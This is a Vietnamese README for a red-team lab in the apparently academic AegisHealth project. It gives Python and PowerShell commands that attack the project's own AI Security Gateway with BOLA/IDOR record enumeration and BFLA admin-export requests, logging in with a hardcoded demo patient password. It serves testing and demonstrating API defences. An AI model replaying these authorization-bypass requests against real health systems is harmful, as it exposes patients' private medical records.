# AegisHealth — Red-Team Attack Lab (`attack-lab/`)

Thư mục này dùng để bắn **request HTTP thật** vào **AI Security Gateway** (chạy trên cùng máy `http://127.0.0.1:8000` hoặc từ **Máy 3 qua mạng LAN** tới `http://<IP_MAY_2>:8000`).

## 1. Chạy tự động 5 kịch bản bằng Python

```powershell
# Chạy trên cùng 1 máy
.\.venv\Scripts\python.exe attack-lab\run_scenarios.py --target http://127.0.0.1:8000 --scenario all

# Chạy từ Máy 3 bắn sang Máy 2 qua mạng LAN
.\.venv\Scripts\python.exe attack-lab\run_scenarios.py --target http://192.168.1.20:8000 --scenario bola
.\.venv\Scripts\python.exe attack-lab\run_scenarios.py --target http://192.168.1.20:8000 --scenario bfla
.\.venv\Scripts\python.exe attack-lab\run_scenarios.py --target http://192.168.1.20:8000 --scenario bopla
.\.venv\Scripts\python.exe attack-lab\run_scenarios.py --target http://192.168.1.20:8000 --scenario insider
```

## 2. Chạy thủ công bằng `curl` / PowerShell / Burp Suite (Demo live trước hội đồng)

```powershell
# Bước 1: Đăng nhập lấy JWT thật của Bệnh nhân Nguyễn Văn An (ID #1)
$login = Invoke-RestMethod -Method Post -Uri "http://127.0.0.1:8000/api/v1/auth/login" `
  -ContentType "application/json" `
  -Body '{"email":"bn.an@aegishealth.vn","password":"Aegis@123"}'
$token = $login.access_token

# Bước 2: Tấn công BOLA/IDOR — sửa ID để đọc bệnh án của người khác (#2, #3, #4, #8)
Invoke-WebRequest -Uri "http://127.0.0.1:8000/api/v1/records/2" -Headers @{ Authorization = "Bearer $token" }
Invoke-WebRequest -Uri "http://127.0.0.1:8000/api/v1/records/3" -Headers @{ Authorization = "Bearer $token" }
Invoke-WebRequest -Uri "http://127.0.0.1:8000/api/v1/records/4" -Headers @{ Authorization = "Bearer $token" }

# Bước 3: Tấn công BFLA — Bệnh nhân gọi API xuất toàn bộ hồ sơ của Admin
Invoke-WebRequest -Uri "http://127.0.0.1:8000/api/v1/admin/export-records" -Headers @{ Authorization = "Bearer $token" }
```
